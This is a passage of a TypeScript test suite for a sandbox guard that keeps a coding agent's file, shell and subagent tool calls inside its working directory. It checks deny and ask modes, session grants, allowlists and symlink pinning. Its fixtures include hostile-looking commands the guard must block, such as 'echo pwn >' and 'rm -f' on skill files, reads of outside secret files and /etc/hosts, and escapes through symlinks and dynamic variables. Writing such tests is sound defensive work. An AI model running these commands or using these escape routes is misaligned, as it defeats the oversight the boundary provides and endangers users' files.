import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { mkdirSync, renameSync, statSync, symlinkSync, unlinkSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { afterEach, describe, it } from "node:test";
import {
  addOutsideCwdAllowlistEntry,
  clearCwdBoundarySessionGrants,
  CWD_CHOICE_ALLOW_DIR_SESSION,
  CWD_CHOICE_ALLOW_ONCE,
  CWD_CHOICE_ALLOW_PATH_SESSION,
  CWD_CHOICE_ALWAYS_ALLOW_PATH,
  CWD_CHOICE_ALWAYS_ALLOW_SYMLINK,
  CWD_CHOICE_DENY,
  evaluateCwdBoundaryAccess,
  evaluateCwdBoundaryStageAForFileTools,
  findEscapingSymlinkInCwd,
  isBundledPiConfigAssetPath,
  isInstalledSkillPath,
  isReadOnlyPiInternalPath,
  type LoadedSkillFilePin,
  loadOutsideCwdAllowlists,
  pinLoadedSkillFiles,
  renderPinnedSkillReadResult,
  resolveCwdBoundaryRoot,
  scanBashOutsideCwdTargets,
  scanEscapingSymlinksInCwd,
  syncExistingOutsideSymlinksToAllowlist,
} from "../../../extensions/orchestrator/cwd-boundary.js";
import {
  clearSettingsCache,
  resolveEffectiveOutsideCwdAccess,
} from "../../../extensions/orchestrator/project-settings.js";
import { withIsolatedHome } from "../helpers/isolated-env.js";
import { makeTempDir } from "../helpers/temp-dirs.js";

const cleanups: Array<() => void> = [];

afterEach(() => {
  while (cleanups.length > 0) cleanups.pop()!();
  clearSettingsCache();
});

function setupSandbox() {
  const dir = makeTempDir("cwd-boundary-");
  const home = join(dir, "home");
  const repo = join(dir, "repo");
  const sibling = join(dir, "repo-other");
  mkdirSync(join(home, ".pi", "agent", "skills", "demo"), { recursive: true });
  mkdirSync(join(repo, "sub"), { recursive: true });
  mkdirSync(sibling, { recursive: true });
  writeFileSync(join(repo, "inside.txt"), "ok");
  writeFileSync(join(sibling, "secret.txt"), "outside");
  writeFileSync(join(home, ".pi", "agent", "skills", "demo", "SKILL.md"), "# skill");
  return { dir, home, repo, sibling };
}

describe("resolveEffectiveOutsideCwdAccess (global-vs-project precedence)", () => {
  it("enforces most-restrictive-wins between global and project layers plus env & subagent tightening", () => {
    const cases: Array<{
      name: string;
      globalVal?: string;
      projectVal?: string;
      envVal?: string;
      inherited?: string;
      expected: string;
    }> = [
      { name: "defaults to allow", expected: "allow" },
      { name: "project tightens allow -> ask", globalVal: "allow", projectVal: "ask", expected: "ask" },
      { name: "project cannot weaken global deny -> allow", globalVal: "deny", projectVal: "allow", expected: "deny" },
      { name: "project cannot weaken global ask -> allow", globalVal: "ask", projectVal: "allow", expected: "ask" },
      { name: "project tightens global ask -> deny", globalVal: "ask", projectVal: "deny", expected: "deny" },
      { name: "explicit env overrides file layers", globalVal: "deny", envVal: "allow", expected: "allow" },
      { name: "subagent inherited mode tightens allow -> deny", globalVal: "allow", inherited: "deny", expected: "deny" },
    ];

    for (const tc of cases) {
      const dir = makeTempDir("cwd-pref-");
      const home = join(dir, "home");
      const repo = join(dir, "proj");
      mkdirSync(join(repo, ".pi"), { recursive: true });
      mkdirSync(join(home, ".pi"), { recursive: true });
      if (tc.globalVal) {
        writeFileSync(join(home, ".pi", "pi-config-settings.json"), JSON.stringify({ outside_cwd_access: tc.globalVal }));
      }
      if (tc.projectVal) {
        writeFileSync(join(repo, ".pi", "pi-config-settings.json"), JSON.stringify({ outside_cwd_access: tc.projectVal }));
      }
      const restoreHome = withIsolatedHome(home);
      clearSettingsCache();
      try {
        const env: NodeJS.ProcessEnv = {};
        if (tc.envVal) env.PI_OUTSIDE_CWD_ACCESS = tc.envVal;
        if (tc.inherited) {
          env.PI_SUBAGENT_CHILD = "1";
          env.PI_CWD_BOUNDARY_MODE = tc.inherited;
        }
        assert.equal(resolveEffectiveOutsideCwdAccess(repo, env), tc.expected, tc.name);
      } finally {
        restoreHome();
        clearSettingsCache();
      }
    }
  });
});

describe("evaluateCwdBoundaryAccess (deny & allow modes)", () => {
  it("fast-paths allow mode and enforces path, symlink, prefix, tool, and Pi-internal rules in deny mode", async () => {
    const { home, repo, sibling } = setupSandbox();
    const escapeLink = join(repo, "escape-link");
    symlinkSync(sibling, escapeLink);
    const repoLink = join(home, "repo-symlink");
    symlinkSync(repo, repoLink);

    // allow mode permits outside access
    assert.equal(
      await evaluateCwdBoundaryAccess({
        toolName: "write",
        input: { path: join(sibling, "x.txt") },
        cwd: repo,
        mode: "allow",
        homeDir: home,
      }),
      undefined,
    );

    // Table-driven deny cases
    const cases: Array<{
      name: string;
      toolName: string;
      input: Record<string, unknown>;
      cwd?: string;
      blocked: boolean;
    }> = [
      { name: "read inside cwd", toolName: "read", input: { path: "inside.txt" }, blocked: false },
      { name: "read inside symlinked cwd", toolName: "read", input: { path: "inside.txt" }, cwd: repoLink, blocked: false },
      { name: "read sibling prefix collision (/repo-other)", toolName: "read", input: { path: join(sibling, "secret.txt") }, blocked: true },
      { name: "read through symlink escaping cwd", toolName: "read", input: { path: join(escapeLink, "secret.txt") }, blocked: true },
      { name: "write new file under escaping symlink", toolName: "write", input: { path: join(escapeLink, "new.txt") }, blocked: true },
      { name: "edit outside file", toolName: "edit", input: { path: "../repo-other/secret.txt" }, blocked: true },
      { name: "grep outside dir", toolName: "grep", input: { path: sibling }, blocked: true },
      { name: "ls omitted path defaults inside cwd", toolName: "ls", input: {}, blocked: false },
      { name: "read installed skill auto-allowed", toolName: "read", input: { path: join(home, ".pi", "agent", "skills", "demo", "SKILL.md") }, blocked: false },
      { name: "write to installed skill still blocked", toolName: "write", input: { path: join(home, ".pi", "agent", "skills", "demo", "SKILL.md") }, blocked: true },
      { name: "bash argv[0] binary + /dev/null allowed", toolName: "bash", input: { command: "/usr/bin/env bash -c 'echo hi 2>/dev/null'" }, blocked: false },
      { name: "bash reading outside file blocked", toolName: "bash", input: { command: `cat ${join(sibling, "secret.txt")}` }, blocked: true },
      { name: "bash cd outside blocked", toolName: "bash", input: { command: `cd ${sibling} && ls` }, blocked: true },
      { name: "bash dynamic cd blocked", toolName: "bash", input: { command: "cd $UNKNOWN_DIR && ls" }, blocked: true },
      { name: "bash redirect outside blocked", toolName: "bash", input: { command: `echo x > ${join(sibling, "out.txt")}` }, blocked: true },
      { name: "subagent outside cwd blocked", toolName: "subagent", input: { agent: "worker", cwd: sibling, task: "hi" }, blocked: true },
      { name: "subagent tasks[] outside cwd blocked", toolName: "subagent", input: { tasks: [{ agent: "worker", cwd: sibling, task: "hi" }] }, blocked: true },
      { name: "subagent inside subdir allowed", toolName: "subagent", input: { agent: "worker", cwd: join(repo, "sub"), task: "hi" }, blocked: false },
      { name: "coms_peer_spawn outside cwd blocked", toolName: "coms_peer_spawn", input: { cname: "p", cwd: sibling }, blocked: true },
      { name: "fetch_content HTTP URL allowed", toolName: "fetch_content", input: { url: "https://example.com/page" }, blocked: false },
      { name: "fetch_content outside local file blocked", toolName: "fetch_content", input: { url: join(sibling, "video.mp4") }, blocked: true },
    ];

    for (const tc of cases) {
      const res = await evaluateCwdBoundaryAccess({
        toolName: tc.toolName,
        input: tc.input,
        cwd: tc.cwd ?? repo,
        mode: "deny",
        homeDir: home,
        env: { PI_CODING_AGENT_DIR: join(home, ".pi", "agent") },
      });
      assert.equal(Boolean(res?.block), tc.blocked, `${tc.name}: expected blocked=${tc.blocked}, got ${JSON.stringify(res)}`);
    }
  });
});

describe("evaluateCwdBoundaryAccess (ask mode, headless fail-closed, session grants)", () => {
  it("fails closed when headless and honors Deny, Allow Once, Allow Path, and Allow Directory grants", async () => {
    const { home, repo, sibling } = setupSandbox();
    const targetA = join(sibling, "secret.txt");
    const targetB = join(sibling, "other.txt");
    const sid = "sess-cwd-ask-1";
    cleanups.push(() => clearCwdBoundarySessionGrants(sid));

    // Headless fails closed
    const headless = await evaluateCwdBoundaryAccess({
      toolName: "read",
      input: { path: targetA },
      cwd: repo,
      mode: "ask",
      sessionId: sid,
      ui: null,
      homeDir: home,
    });
    assert.equal(headless?.block, true);

    // Deny choice blocks
    const denied = await evaluateCwdBoundaryAccess({
      toolName: "write",
      input: { path: targetA },
      cwd: repo,
      mode: "ask",
      sessionId: sid,
      ui: { select: async () => CWD_CHOICE_DENY },
      homeDir: home,
    });
    assert.equal(denied?.block, true);

    // Allow Once permits once and records per-call writable path
    let prompts = 0;
    const once = await evaluateCwdBoundaryAccess({
      toolName: "bash",
      input: { command: `echo hi > ${targetA}` },
      cwd: repo,
      toolCallId: "tc-1",
      mode: "ask",
      sessionId: sid,
      ui: {
        select: async () => {
          prompts++;
          return CWD_CHOICE_ALLOW_ONCE;
        },
      },
      homeDir: home,
    });
    assert.equal(once, undefined);
    assert.equal(prompts, 1);

    // Allow Path caches exact path only
    const pathAllow = await evaluateCwdBoundaryAccess({
      toolName: "read",
      input: { path: targetA },
      cwd: repo,
      mode: "ask",
      sessionId: sid,
      ui: {
        select: async () => {
          prompts++;
          return CWD_CHOICE_ALLOW_PATH_SESSION;
        },
      },
      homeDir: home,
    });
    assert.equal(pathAllow, undefined);
    assert.equal(prompts, 2);
    // Repeat on targetA does not re-prompt
    assert.equal(
      await evaluateCwdBoundaryAccess({
        toolName: "read",
        input: { path: targetA },
        cwd: repo,
        mode: "ask",
        sessionId: sid,
        ui: {
          select: async () => {
            prompts++;
            return CWD_CHOICE_DENY;
          },
        },
        homeDir: home,
      }),
      undefined,
    );
    assert.equal(prompts, 2);

    // Allow Directory caches sibling files under the same directory
    assert.equal(
      await evaluateCwdBoundaryAccess({
        toolName: "read",
        input: { path: targetB },
        cwd: repo,
        mode: "ask",
        sessionId: sid,
        ui: {
          select: async () => {
            prompts++;
            return CWD_CHOICE_ALLOW_DIR_SESSION;
          },
        },
        homeDir: home,
      }),
      undefined,
    );
    assert.equal(prompts, 3);
    assert.equal(
      await evaluateCwdBoundaryAccess({
        toolName: "write",
        input: { path: join(sibling, "new.txt") },
        cwd: repo,
        mode: "ask",
        sessionId: sid,
        ui: {
          select: async () => {
            prompts++;
            return CWD_CHOICE_DENY;
          },
        },
        homeDir: home,
      }),
      undefined,
    );
    assert.equal(prompts, 3);

    // Clearing session grants forces prompt again
    assert.equal(clearCwdBoundarySessionGrants(sid), 2);
  });

  it("enforces separate outside_cwd_allowlist and outside_symlinks_cwd_allowlist with target pinning & ask persistence", async () => {
    const { dir, home, repo, sibling } = setupSandbox();
    const otherOutside = join(dir, "other-outside");
    mkdirSync(otherOutside, { recursive: true });
    writeFileSync(join(otherOutside, "other.txt"), "other");
    const linkInRepo = join(repo, "my-link");
    symlinkSync(sibling, linkInRepo);
    const evilLink = join(repo, "evil-link");
    symlinkSync(otherOutside, evilLink);

    const found = findEscapingSymlinkInCwd("my-link/secret.txt", repo, repo, home);
    assert.equal(found?.symlinkPath, linkInRepo);
    assert.equal(found?.canonicalLinkTarget, sibling);

    // 1. outside_symlinks_cwd_allowlist allows ONLY access through that symlink, NOT direct external access
    const symlinkOnly = { outsidePaths: [], outsideSymlinks: [`my-link -> ${sibling}`] };
    assert.equal(
      await evaluateCwdBoundaryAccess({
        toolName: "read",
        input: { path: "my-link/secret.txt" },
        cwd: repo,
        mode: "deny",
        allowlists: symlinkOnly,
        homeDir: home,
      }),
      undefined,
    );
    assert.equal(
      (
        await evaluateCwdBoundaryAccess({
          toolName: "read",
          input: { path: join(sibling, "secret.txt") },
          cwd: repo,
          mode: "deny",
          allowlists: symlinkOnly,
          homeDir: home,
        })
      )?.block,
      true,
    );
    // Unlisted symlink OR repointed pinned symlink is blocked
    assert.equal(
      (
        await evaluateCwdBoundaryAccess({
          toolName: "read",
          input: { path: "evil-link/other.txt" },
          cwd: repo,
          mode: "deny",
          allowlists: symlinkOnly,
          homeDir: home,
        })
      )?.block,
      true,
    );
    assert.equal(
      (
        await evaluateCwdBoundaryAccess({
          toolName: "read",
          input: { path: "my-link/secret.txt" },
          cwd: repo,
          mode: "deny",
          allowlists: { outsidePaths: [], outsideSymlinks: [`my-link -> ${otherOutside}`] },
          homeDir: home,
        })
      )?.block,
      true,
    );

    // 2. outside_cwd_allowlist allows real external paths directly
    const pathOnly = { outsidePaths: [otherOutside], outsideSymlinks: [] };
    assert.equal(
      await evaluateCwdBoundaryAccess({
        toolName: "write",
        input: { path: join(otherOutside, "new.txt") },
        cwd: repo,
        mode: "deny",
        allowlists: pathOnly,
        homeDir: home,
      }),
      undefined,
    );

    // 3. ask mode Always Allow persists into the matching setting key
    const restoreHome = withIsolatedHome(home);
    mkdirSync(join(home, ".pi"), { recursive: true });
    mkdirSync(join(repo, ".pi"), { recursive: true });
    clearSettingsCache();
    try {
      const saveDirect = addOutsideCwdAllowlistEntry(repo, "outside_cwd_allowlist", otherOutside);
      assert.equal(saveDirect.ok, true);
      const askSymlink = await evaluateCwdBoundaryAccess({
        toolName: "read",
        input: { path: "my-link/secret.txt" },
        cwd: repo,
        mode: "ask",
        sessionId: "s-persist",
        ui: { select: async () => CWD_CHOICE_ALWAYS_ALLOW_SYMLINK, notify: () => {} },
        homeDir: home,
      });
      assert.equal(askSymlink, undefined);
      const askDirect = await evaluateCwdBoundaryAccess({
        toolName: "read",
        input: { path: join(sibling, "secret.txt") },
        cwd: repo,
        mode: "ask",
        sessionId: "s-persist",
        ui: { select: async () => CWD_CHOICE_ALWAYS_ALLOW_PATH, notify: () => {} },
        homeDir: home,
      });
      assert.equal(askDirect, undefined);
      const loaded = loadOutsideCwdAllowlists(repo);
      assert.ok(loaded.outsidePaths.includes(otherOutside));
      assert.ok(loaded.outsidePaths.includes(join(sibling, "secret.txt")));
      assert.ok(loaded.outsideSymlinks.includes(`my-link -> ${sibling}`));
    } finally {
      restoreHome();
      clearSettingsCache();
    }
  });

  it("auto-populates existing escaping symlinks into outside_symlinks_cwd_allowlist without overwriting pins on repoint", () => {
    const { dir, home, repo, sibling } = setupSandbox();
    const otherOutside = join(dir, "other-outside");
    mkdirSync(otherOutside, { recursive: true });
    writeFileSync(join(otherOutside, "secret.txt"), "repointed");

    // Escaping symlink (should be discovered & pinned), internal symlink, broken symlink, and .pi/tmp symlink (all skipped)
    mkdirSync(join(repo, ".pi", "skills"), { recursive: true });
    mkdirSync(join(repo, ".pi", "tmp"), { recursive: true });
    mkdirSync(join(repo, "node_modules"), { recursive: true });
    symlinkSync(sibling, join(repo, ".pi", "skills", "ext-skill"));
    symlinkSync(join(repo, "inside.txt"), join(repo, "internal-link.txt"));
    symlinkSync(join(dir, "does-not-exist"), join(repo, "broken-link"));
    symlinkSync(sibling, join(repo, ".pi", "tmp", "scratch-link"));
    symlinkSync(sibling, join(repo, "node_modules", "ignored-link"));

    const found = scanEscapingSymlinksInCwd(repo, { homeDir: home });
    assert.deepEqual(found, [{ symlinkPath: ".pi/skills/ext-skill", canonicalLinkTarget: sibling }]);

    const restoreHome = withIsolatedHome(home);
    try {
      clearSettingsCache();
      // Non-interactive / subagent / supervised peer must never mutate settings
      assert.equal(
        syncExistingOutsideSymlinksToAllowlist(repo, { interactive: false, homeDir: home }).skippedReason,
        "non_interactive",
      );
      assert.equal(
        syncExistingOutsideSymlinksToAllowlist(repo, {
          interactive: true,
          env: { PI_COMS_SUPERVISED_PEER: "1" },
          homeDir: home,
        }).skippedReason,
        "non_interactive",
      );

      // Interactive startup/reload populates target-pinned entry
      const first = syncExistingOutsideSymlinksToAllowlist(repo, { interactive: true, env: {}, homeDir: home });
      assert.deepEqual(first.added, [`.pi/skills/ext-skill -> ${sibling}`]);
      assert.equal(first.total, 1);

      // Idempotent on repeat reload
      const second = syncExistingOutsideSymlinksToAllowlist(repo, { interactive: true, env: {}, homeDir: home });
      assert.deepEqual(second.added, []);
      assert.equal(second.total, 1);

      // Anti-repoint: repointing the symlink + reloading must NOT overwrite or duplicate the original pin
      unlinkSync(join(repo, ".pi", "skills", "ext-skill"));
      symlinkSync(otherOutside, join(repo, ".pi", "skills", "ext-skill"));
      const afterRepoint = syncExistingOutsideSymlinksToAllowlist(repo, { interactive: true, env: {}, homeDir: home });
      assert.deepEqual(afterRepoint.added, []);
      const loaded = loadOutsideCwdAllowlists(repo);
      assert.deepEqual(loaded.outsideSymlinks, [`.pi/skills/ext-skill -> ${sibling}`]);
    } finally {
      restoreHome();
      clearSettingsCache();
    }
  });
});

describe("cwd boundary helpers & bash outside-cwd target scanning", () => {
  it("resolves subagent inherited boundary root, Pi-internal read-only paths, and static bash scanner targets", () => {
    const { home, repo, sibling } = setupSandbox();

    assert.equal(
      resolveCwdBoundaryRoot(join(repo, "sub"), { PI_SUBAGENT_CHILD: "1", PI_CWD_BOUNDARY_ROOT: repo }, home),
      repo,
    );
    assert.equal(
      resolveCwdBoundaryRoot(join(repo, "sub"), { PI_COMS_SUPERVISED_PEER: "1", PI_CWD_BOUNDARY_ROOT: repo }, home),
      repo,
    );
    assert.equal(isReadOnlyPiInternalPath("/tmp/pi-bash-abc123.log", {}, home), true);
    assert.equal(
      isReadOnlyPiInternalPath(join(home, ".pi", "agent", "npm", "node_modules", "@earendil-works", "pi-coding-agent", "docs", "extensions.md"), {}, home),
      true,
    );
    assert.equal(isReadOnlyPiInternalPath(join(sibling, "secret.txt"), {}, home), false);

    // Bare escaping symlink caught by static bash scanner
    symlinkSync(sibling, join(repo, "bare_escape_link"));
    assert.equal(scanBashOutsideCwdTargets("cat bare_escape_link", repo, repo, home).targets.length, 1);
    assert.equal(scanBashOutsideCwdTargets('echo hi > "$OUTSIDE_FILE"', repo, repo, home).unresolved.length, 1);
    assert.equal(scanBashOutsideCwdTargets("echo ok > /tmp/outside.txt", repo, repo, home).targets.length, 1);
    assert.equal(scanBashOutsideCwdTargets('rg -n "/var/tmp" inside.txt', repo, repo, home).targets.length, 0);
    assert.equal(scanBashOutsideCwdTargets('rtk rg -n "/var/tmp" inside.txt', repo, repo, home).targets.length, 0);
    assert.equal(scanBashOutsideCwdTargets('rtk rg -n "/var/tmp" /etc/hosts', repo, repo, home).targets[0]?.path, "/etc/hosts");
    assert.equal(scanBashOutsideCwdTargets('gh pr comment 1736 --body "/verified cancel"', repo, repo, home).targets.length, 0);
    assert.equal(scanBashOutsideCwdTargets('gh pr comment 1736 --body-file /etc/hosts', repo, repo, home).targets[0]?.path, "/etc/hosts");
    assert.equal(scanBashOutsideCwdTargets('git commit -m "/reload fix"', repo, repo, home).targets.length, 0);
    // Bash default-value fallback expansion `${VAR:-default}` resolves cleanly against allowlists / boundary
    const defaultFallback = scanBashOutsideCwdTargets('python3 "${UNSET_DIR:-$HOME/.pi/agent/scripts}/run.py"', repo, repo, home);
    assert.equal(defaultFallback.unresolved.length, 0);
    assert.equal(defaultFallback.targets[0]?.path, join(home, ".pi", "agent", "scripts", "run.py"));
    // Runtime/dynamically assigned variable with a safe default MUST stay unresolved (#1732),
    // including when inherited into nested `bash -c` / `sh -c` invocations.
    const dynFallback = scanBashOutsideCwdTargets('D=$(pwd); cat "${D:-./README.md}"', repo, repo, home);
    assert.ok(dynFallback.unresolved.length > 0);
    const nestedDynFallback = scanBashOutsideCwdTargets('D=$(pwd); bash -c \'cd "${D:-.}"\'', repo, repo, home);
    assert.ok(nestedDynFallback.unresolved.length > 0);
  });
});

describe("read-only access to symlinked skill roots, symlinked skills, session spills (#1753)", () => {
  function setupSymlinkedSkillRoot() {
    const { dir, home, repo, sibling } = setupSandbox();
    const externalSkills = join(dir, "dotfiles", "skills");
    mkdirSync(join(externalSkills, "alpha"), { recursive: true });
    writeFileSync(join(externalSkills, "alpha", "SKILL.md"), "# alpha skill\n");
    mkdirSync(join(home, ".agents"), { recursive: true });
    symlinkSync(externalSkills, join(home, ".agents", "skills"));
    return { dir, home, repo, sibling, externalSkills, env: {} as NodeJS.ProcessEnv };
  }

  function setupSymlinkedIndividualSkills() {
    const { dir, home, repo, sibling } = setupSandbox();
    const externalRoot = join(dir, "external");
    const externalRex = join(externalRoot, "rex");
    const externalPiSkill = join(externalRoot, "pi-skill");
    mkdirSync(externalRex, { recursive: true });
    mkdirSync(externalPiSkill, { recursive: true });
    writeFileSync(join(externalRex, "SKILL.md"), "# rex skill\n");
    writeFileSync(join(externalPiSkill, "SKILL.md"), "# pi skill\n");
    mkdirSync(join(home, ".agents", "skills"), { recursive: true });
    writeFileSync(join(home, ".agents", "secret.txt"), "secret");
    symlinkSync(join(sibling, "secret.txt"), join(externalRex, "escape"));
    symlinkSync(externalRex, join(home, ".agents", "skills", "rex"));
    symlinkSync(externalPiSkill, join(home, ".pi", "agent", "skills", "pi-skill"));
    return { dir, home, repo, sibling, externalRoot, externalRex, externalPiSkill, env: {} as NodeJS.ProcessEnv };
  }

  it("allows read through a symlinked ~/.agents/skills root", async () => {
    const { home, repo, env } = setupSymlinkedSkillRoot();
    const skillPath = join(home, ".agents", "skills", "alpha", "SKILL.md");

    assert.equal(
      await evaluateCwdBoundaryAccess({ toolName: "read", input: { path: skillPath }, cwd: repo, mode: "deny", homeDir: home, env }),
      undefined,
    );
    assert.equal(
      await evaluateCwdBoundaryAccess({ toolName: "read", input: { path: "~/.agents/skills/alpha/SKILL.md" }, cwd: repo, mode: "deny", homeDir: home, env }),
      undefined,
    );
  });

  it("blocks mutating file tools on a symlinked ~/.agents/skills root", async () => {
    const { home, repo, env } = setupSymlinkedSkillRoot();
    const skillPath = join(home, ".agents", "skills", "alpha", "SKILL.md");

    for (const toolName of ["write", "edit"] as const) {
      assert.equal(
        (await evaluateCwdBoundaryAccess({ toolName, input: { path: skillPath }, cwd: repo, mode: "deny", homeDir: home, env }))?.block,
        true,
        `${toolName} on symlinked skill root must be blocked`,
      );
    }
  });

  it("blocks mutating shell commands on a symlinked ~/.agents/skills root", async () => {
    const { home, repo, env } = setupSymlinkedSkillRoot();
    const skillPath = join(home, ".agents", "skills", "alpha", "SKILL.md");

    assert.equal(
      (await evaluateCwdBoundaryAccess({ toolName: "bash", input: { command: `echo pwn > ${skillPath}` }, cwd: repo, mode: "deny", homeDir: home, env }))?.block,
      true,
    );
    assert.equal(
      (await evaluateCwdBoundaryAccess({ toolName: "bash", input: { command: `rm -f ${skillPath}` }, cwd: repo, mode: "deny", homeDir: home, env }))?.block,
      true,
    );
  });

  it("blocks direct read of a symlinked skill root destination outside ~/.agents/skills", async () => {
    const { home, repo, externalSkills, env } = setupSymlinkedSkillRoot();
    const directExternalPath = join(externalSkills, "alpha", "SKILL.md");

    assert.equal(
      (await evaluateCwdBoundaryAccess({ toolName: "read", input: { path: directExternalPath }, cwd: repo, mode: "deny", homeDir: home, env }))?.block,
      true,
    );
  });

  it("allows read through a symlinked individual skill directory under ~/.agents/skills", async () => {
    const { home, repo, env } = setupSymlinkedIndividualSkills();
    const rexPath = join(home, ".agents", "skills", "rex", "SKILL.md");

    assert.equal(
      await evaluateCwdBoundaryAccess({ toolName: "read", input: { path: rexPath }, cwd: repo, mode: "deny", homeDir: home, env }),
      undefined,
    );
    assert.equal(
      await evaluateCwdBoundaryAccess({ toolName: "read", input: { path: "~/.agents/skills/rex/SKILL.md" }, cwd: repo, mode: "deny", homeDir: home, env }),
      undefined,
    );
  });

  it("allows read through a symlinked individual skill directory under ~/.pi/agent/skills", async () => {
    const { home, repo, env } = setupSymlinkedIndividualSkills();

    assert.equal(
      await evaluateCwdBoundaryAccess({
        toolName: "read",
        input: { path: "~/.pi/agent/skills/pi-skill/SKILL.md" },
        cwd: repo,
        mode: "deny",
        homeDir: home,
        env,
      }),
      undefined,
    );
  });

  it("blocks mutating file tools on a symlinked individual skill directory", async () => {
    const { home, repo, env } = setupSymlinkedIndividualSkills();
    const rexPath = join(home, ".agents", "skills", "rex", "SKILL.md");

    for (const toolName of ["write", "edit"] as const) {
      assert.equal(
        (
          await evaluateCwdBoundaryAccess({
            toolName,
            input: { path: rexPath },
            cwd: repo,
            mode: "deny",
            homeDir: home,
            env,
          })
        )?.block,
        true,
        `${toolName} on symlinked skill dir must be blocked`,
      );
    }
  });

  it("blocks mutating or escaping shell commands on a symlinked individual skill directory", async () => {
    const { home, repo, env } = setupSymlinkedIndividualSkills();
    const rexPath = join(home, ".agents", "skills", "rex", "SKILL.md");

    for (const command of [
      `echo pwn > ${rexPath}`,
      `rm -f ${rexPath}`,
      `cat ${join(home, ".agents", "skills", "rex", "escape")}`,
    ]) {
      assert.equal(
        (
          await evaluateCwdBoundaryAccess({
            toolName: "bash",
            input: { command },
            cwd: repo,
            mode: "deny",
            homeDir: home,
            env,
          })
        )?.block,
        true,
        `${command} on symlinked skill dir must be blocked`,
      );
    }
  });

  it("allows read-only search tools on a symlinked individual skill directory", async () => {
    const { home, repo, env } = setupSymlinkedIndividualSkills();

    for (const [toolName, input] of [
      ["ls", { path: join(home, ".agents", "skills", "rex") }],
      ["grep", { path: join(home, ".agents", "skills", "rex"), pattern: "rex" }],
      ["find", { path: join(home, ".agents", "skills", "rex") }],
    ] as const) {
      assert.equal(
        await evaluateCwdBoundaryAccess({
          toolName,
          input: input as Record<string, unknown>,
          cwd: repo,
          mode: "deny",
          homeDir: home,
          env,
        }),
        undefined,
        `${toolName} on symlinked skill dir should be allowed`,
      );
    }
  });

  it("blocks parent-directory traversal out of a symlinked skill directory", async () => {
    const { home, repo, env } = setupSymlinkedIndividualSkills();

    assert.equal(
      (
        await evaluateCwdBoundaryAccess({
          toolName: "read",
          input: { path: "~/.agents/skills/rex/../../secret.txt" },
          cwd: repo,
          mode: "deny",
          homeDir: home,
          env,
        })
      )?.block,
      true,
    );
  });

  it("blocks nested escaping symlinks inside a symlinked skill directory", async () => {
    const { home, repo, env } = setupSymlinkedIndividualSkills();

    assert.equal(
      (
        await evaluateCwdBoundaryAccess({
          toolName: "read",
          input: { path: "~/.agents/skills/rex/escape" },
          cwd: repo,
          mode: "deny",
          homeDir: home,
          env,
        })
      )?.block,
      true,
    );
  });

  it("blocks direct read of a symlinked individual skill target outside skill roots", async () => {
    const { home, repo, externalRex, env } = setupSymlinkedIndividualSkills();

    assert.equal(
      (
        await evaluateCwdBoundaryAccess({
          toolName: "read",
          input: { path: join(externalRex, "SKILL.md") },
          cwd: repo,
          mode: "deny",
          homeDir: home,
          env,
        })
      )?.block,
      true,
    );
  });

  it("blocks escaping symlinks nested inside a regular skill directory", async () => {
    const { home, repo, sibling, env } = setupSymlinkedIndividualSkills();
    const regularSkillDir = join(home, ".agents", "skills", "regular");
    mkdirSync(regularSkillDir, { recursive: true });
    writeFileSync(join(regularSkillDir, "SKILL.md"), "# regular\n");
    symlinkSync(join(sibling, "secret.txt"), join(regularSkillDir, "escape"));

    assert.equal(
      (
        await evaluateCwdBoundaryAccess({
          toolName: "read",
          input: { path: "~/.agents/skills/regular/escape" },
          cwd: repo,
          mode: "deny",
          homeDir: home,
          env,
        })
      )?.block,
      true,
    );
  });

  it("blocks non-skill symlinks under skill roots or ~/.pi/agent/git", async () => {
    const { dir, home, repo, sibling, env } = setupSymlinkedIndividualSkills();
    // 1. Direct file symlink in ~/.agents/skills
    symlinkSync(join(sibling, "secret.txt"), join(home, ".agents", "skills", "secret-link"));
    // 2. Directory symlink to a non-skill directory (no SKILL.md)
    symlinkSync(sibling, join(home, ".agents", "skills", "non-skill-dir"));
    // 3. Directory symlink whose SKILL.md itself escapes outside the directory
    const spoofDir = join(dir, "spoof");
    mkdirSync(spoofDir, { recursive: true });
    symlinkSync(join(sibling, "secret.txt"), join(spoofDir, "SKILL.md"));
    symlinkSync(spoofDir, join(home, ".agents", "skills", "spoof"));
    // 4. Symlink inside ~/.pi/agent/git
    mkdirSync(join(home, ".pi", "agent", "git", "org", "pkg"), { recursive: true });
    symlinkSync(join(sibling, "secret.txt"), join(home, ".pi", "agent", "git", "org", "pkg", "escape"));

    for (const target of [
      "~/.agents/skills/secret-link",
      "~/.agents/skills/non-skill-dir/secret.txt",
      "~/.agents/skills/spoof/SKILL.md",
      "~/.pi/agent/git/org/pkg/escape",
    ]) {
      assert.equal(
        (await evaluateCwdBoundaryAccess({ toolName: "read", input: { path: target }, cwd: repo, mode: "deny", homeDir: home, env }))?.block,
        true,
        `non-skill symlink ${target} must be blocked`,
      );
    }
  });

  it("allows session spill logs read through a symlinked sessions root", async () => {
    const { dir, home, repo } = setupSandbox();
    const externalSessions = join(dir, "local", "pi-sessions");
    mkdirSync(join(externalSessions, "proj", "sess-1", "local"), { recursive: true });
    writeFileSync(join(externalSessions, "proj", "sess-1", "local", "0001.log"), "spill\n");
    symlinkSync(externalSessions, join(home, ".pi", "agent", "sessions"));

    assert.equal(
      await evaluateCwdBoundaryAccess({
        toolName: "read",
        input: { path: "~/.pi/agent/sessions/proj/sess-1/local/0001.log" },
        cwd: repo,
        mode: "deny",
        homeDir: home,
        env: {},
      }),
      undefined,
    );
  });

  it("blocks non-spill logs when a symlinked sessions root sits under an ancestor named local", async () => {
    const { dir, home, repo } = setupSandbox();
    const externalSessions = join(dir, "local", "pi-sessions");
    mkdirSync(join(externalSessions, "proj", "sess-1", "local"), { recursive: true });
    writeFileSync(join(externalSessions, "unrelated.log"), "not a spill\n");
    writeFileSync(join(externalSessions, "proj", "sess-1", "local", "0001.log"), "spill\n");
    symlinkSync(externalSessions, join(home, ".pi", "agent", "sessions"));

    // Unrelated .log directly under the symlinked store (only ancestor dir is named "local")
    assert.equal(
      (
        await evaluateCwdBoundaryAccess({
          toolName: "read",
          input: { path: "~/.pi/agent/sessions/unrelated.log" },
          cwd: repo,
          mode: "deny",
          homeDir: home,
          env: {},
        })
      )?.block,
      true,
    );
    // Direct read of the external session spill target without going through ~/.pi/agent/sessions
    assert.equal(
      (
        await evaluateCwdBoundaryAccess({
          toolName: "read",
          input: { path: join(externalSessions, "proj", "sess-1", "local", "0001.log") },
          cwd: repo,
          mode: "deny",
          homeDir: home,
          env: {},
        })
      )?.block,
      true,
    );
  });

  it("allows read of a Pi-loaded symlinked SKILL.md file", async () => {
